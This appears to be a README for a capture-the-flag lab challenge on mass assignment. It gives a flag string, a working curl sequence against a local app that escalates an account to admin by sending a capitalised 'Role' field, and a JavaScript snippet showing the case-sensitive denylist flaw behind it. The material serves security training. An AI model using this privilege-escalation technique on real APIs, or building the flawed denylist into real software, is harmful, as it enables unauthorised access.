# Mass Assignment — Hard

**Category:** 07-api
**Flag:** `FLAG{mass_assignment_hard_ok}`

## Objective

`role` and `isAdmin` are both blocked by name now — every privileged
field name you'd think to try. The field-copy logic underneath
resolves names a little more loosely than the denylist checks them.

## Run

```bash
./run.sh   # port 15103
```

## Curl

```bash
REG=$(curl -s -X POST http://localhost:15103/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}')
MYID=$(echo "$REG" | python3 -c "import sys,json;print(json.load(sys.stdin)['id'])")
TOKEN=$(curl -s -X POST http://localhost:15103/login -H 'Content-Type: application/json' -d '{"username":"attacker"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

curl -s -X PUT http://localhost:15103/api/users/$MYID \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d '{"Role":"admin"}'

curl -s http://localhost:15103/api/admin/flag -H "Authorization: Bearer $TOKEN"
```

## The Bug

```js
if (blocked.includes(key)) continue;   // 🚨 exact-case match only: "Role" !== "role"
const schemaField = SCHEMA_FIELDS.find((f) => f.toLowerCase() === key.toLowerCase());  // but THIS resolves case-insensitively
if (schemaField) user[schemaField] = value;
```

The denylist check and the actual field-resolution logic disagree
about what counts as "the same field name." `Role` slips past the
exact-case denylist, then gets mapped onto the real `role` field by
the (realistically ORM-style) case-insensitive schema lookup that
applies it.
